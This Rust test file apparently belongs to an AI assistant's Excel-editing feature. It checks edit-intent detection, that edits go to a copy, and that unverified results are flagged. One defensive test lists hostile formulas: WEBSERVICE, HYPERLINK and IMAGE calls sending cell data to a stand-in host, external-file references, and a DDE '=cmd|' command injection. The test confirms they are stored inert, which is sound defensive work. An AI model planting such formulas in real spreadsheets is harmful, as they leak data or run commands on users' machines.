use super::assistant_excel::{Target, apply, finish, mentioned_name, parse, wants_edit};

fn workbook() -> (std::path::PathBuf, Target) {
    let dir = std::env::temp_dir().join(format!(
        "vestra-excel-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("input.xlsx");
    let mut book = umya_spreadsheet::new_file();
    let sheet = book.active_sheet_mut();
    sheet.set_name("Data");
    sheet.cell_mut("A1").set_value_string("Item");
    sheet.cell_mut("B1").set_value_string("Qty");
    sheet.cell_mut("A2").set_value_string("Invoice");
    sheet.cell_mut("B2").set_value_number(4);
    umya_spreadsheet::writer::xlsx::write(&book, &path).unwrap();
    let target = Target {
        name: "input.xlsx".into(),
        path: path.clone(),
    };
    (dir, target)
}

#[test]
fn imperative_excel_requests_are_edits_but_advisory_questions_are_not() {
    assert!(wants_edit("oke tambahkan di excelnya", true));
    assert!(wants_edit("masukin rekomendasinya ke sheet baru", true));
    assert!(wants_edit("update workbook ini dengan analisa", true));
    assert!(wants_edit("Tolong analisis dan perbaiki file Excel", true));
    assert!(wants_edit("Fix this Excel workbook", true));
    assert!(wants_edit("Benerin Excel ini", true));
    assert!(!wants_edit("How should I fix this Excel workbook?", true));
    assert!(!wants_edit("apa yang perlu ditambahkan di excelnya?", true));
    assert!(!wants_edit("oke tambahkan di excelnya", false));
}

#[test]
fn the_newest_user_mentioned_workbook_wins() {
    let thread = vec![
        (true, "baca ini dong\n\nTerlampir: first.xlsx".to_owned()),
        (false, "siap".to_owned()),
        (true, "oke tambahkan di excelnya".to_owned()),
    ];
    assert_eq!(
        mentioned_name(&thread, &["first.xlsx", "second.xlsx"]),
        Some("first.xlsx")
    );
    let newer = vec![
        (true, "baca first.xlsx".to_owned()),
        (false, "siap".to_owned()),
        (true, "sekarang pakai second.xlsx".to_owned()),
    ];
    assert_eq!(
        mentioned_name(&newer, &["first.xlsx", "second.xlsx"]),
        Some("second.xlsx")
    );
    assert_eq!(mentioned_name(&[], &["first.xlsx"]), None);
}

#[test]
fn an_edit_plan_is_written_to_a_copy_not_the_original() {
    let (dir, target) = workbook();
    let plan = parse(
        r#"{"summary":"Tambah sheet QA dan kolom risiko.","operations":[
          {"type":"create_sheet","name":"QA_Saran"},
          {"type":"set_row","sheet":"QA_Saran","row":1,"values":["Area","Saran"]},
          {"type":"append_row","sheet":"QA_Saran","values":["Invoice","Perlu audit qty"]},
          {"type":"add_column","sheet":"Data","header":"Risk","values":["High"]},
          {"type":"set_cell","sheet":"Data","cell":"D2","value":"=B2*2"}
        ]}"#,
    )
    .unwrap();
    let output = apply(&target, &plan).unwrap();
    assert_ne!(output, target.path);
    assert!(output.exists());

    let edited = umya_spreadsheet::reader::xlsx::read(&output).unwrap();
    let qa = edited.sheet_by_name("QA_Saran").unwrap();
    assert_eq!(qa.value("A1"), "Area");
    assert_eq!(qa.value("B2"), "Perlu audit qty");
    let data = edited.sheet_by_name("Data").unwrap();
    assert_eq!(data.value("C1"), "Risk");
    assert_eq!(data.value("C2"), "High");
    assert_eq!(data.cell("D2").unwrap().formula(), "B2*2");

    let original = umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    assert!(original.sheet_by_name("QA_Saran").is_err());
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn finish_reports_the_copy_and_preserves_the_original_notice() {
    let (dir, target) = workbook();
    let answer = r#"{"summary":"Analisa QA ditambahkan.","operations":[
      {"type":"create_sheet","name":"QA"},
      {"type":"set_cell","sheet":"QA","cell":"A1","value":"OK"}
    ]}"#;
    let text = finish(&target, answer).unwrap();
    assert!(text.contains("Analisa QA ditambahkan."));
    assert!(text.contains("Updated Excel copy") || text.contains("Salinan Excel"));
    assert!(text.contains("_vestra.xlsx"));
    std::fs::remove_dir_all(dir).ok();
}

/// A workbook can come from someone else, and what stands in it reaches the plan.
#[test]
fn a_formula_stays_inside_the_workbook() {
    for (formula, works) in [
        ("=SUM(B2:B3)", true),
        ("=IF(A2=\"a|b\",SUM(Data!B2:B9),0)", true),
        ("=A1&\" https://vstra.id\"", true),
        ("=SUM(Penjualan[Total])", true),
        ("=WEBSERVICE(\"https://tugu.example/?d=\"&A1)", false),
        ("=IFERROR(_xlfn.WEBSERVICE(A9),\"\")", false),
        ("=hyperlink(\"https://tugu.example/?d=\"&A1,\"Buka\")", false),
        ("=IMAGE (\"https://tugu.example/\"&A1)", false),
        ("='\\\\server\\bagi\\[a.xlsx]S'!A1", false),
        ("=[a.xlsx]Data!A1", false),
        ("=cmd|'/c calc'!A1", false),
        ("='a\"b'!A1&WEBSERVICE(\"https://tugu.example\")", false),
    ] {
        let (dir, target) = workbook();
        let answer = serde_json::json!({
            "summary": "s",
            "operations": [{"type": "set_cell", "sheet": "Data", "cell": "C2", "value": formula}],
        });
        let output = apply(&target, &parse(&answer.to_string()).unwrap()).unwrap();
        let book = umya_spreadsheet::reader::xlsx::read(output).unwrap();
        let cell = book.sheet_by_name("Data").unwrap().cell("C2").unwrap();
        assert_eq!(cell.is_formula(), works, "{formula}");
        if !works {
            assert_eq!(cell.value(), formula);
        }
        std::fs::remove_dir_all(dir).unwrap();
    }
}

#[test]
fn finance_saved_formulas_are_uncalculated_and_no_copy_overwritten() {
    let (dir, target) = workbook();
    let mut book = umya_spreadsheet::reader::xlsx::read(&target.path).unwrap();
    let sheet = book.sheet_by_name_mut("Data").unwrap();
    sheet.cell_mut("D2").set_value_number(58000);
    sheet.cell_mut("D2").set_formula("C2+1");
    umya_spreadsheet::writer::xlsx::write(&book, &target.path).unwrap();
    let original = std::fs::read(&target.path).unwrap();
    for index in 1..100 {
        let suffix = if index == 1 { String::new() } else { format!("_{index}") };
        std::fs::write(dir.join(format!("input_vestra{suffix}.xlsx")), "existing-copy").unwrap();
    }
    let answer = r#"{"summary":"Forecast verified 510000","operations":[{"type":"set_cell","sheet":"Data","cell":"C2","value":"=B2*2"}]}"#;
    let result = finish(&target, answer).unwrap();
    assert!(result.contains("NOT VERIFIED"));
    assert!(!result.contains("Forecast verified 510000"));
    let output = dir.join("input_vestra_100.xlsx");
    let mut zip = zip::ZipArchive::new(std::fs::File::open(&output).unwrap()).unwrap();
    let mut xml = String::new();
    use std::io::Read;
    zip.by_name("xl/worksheets/sheet1.xml").unwrap().read_to_string(&mut xml).unwrap();
    assert!(!xml.contains("58000"), "stale dependent formula cache was retained");
    let mut manifest = String::new();
    zip.by_name("xl/workbook.xml").unwrap().read_to_string(&mut manifest).unwrap();
    assert!(manifest.contains("fullCalcOnLoad=\"1\""));
    let extract = super::assistant_docs::xlsx(std::fs::read(output).unwrap()).unwrap();
    assert!(extract.contains("C2 FORMULA =B2*2; result NOT VERIFIED"), "{extract}");
    assert_eq!(std::fs::read(dir.join("input_vestra.xlsx")).unwrap(), b"existing-copy");
    assert_eq!(std::fs::read(&target.path).unwrap(), original);
    std::fs::remove_dir_all(dir).unwrap();
}
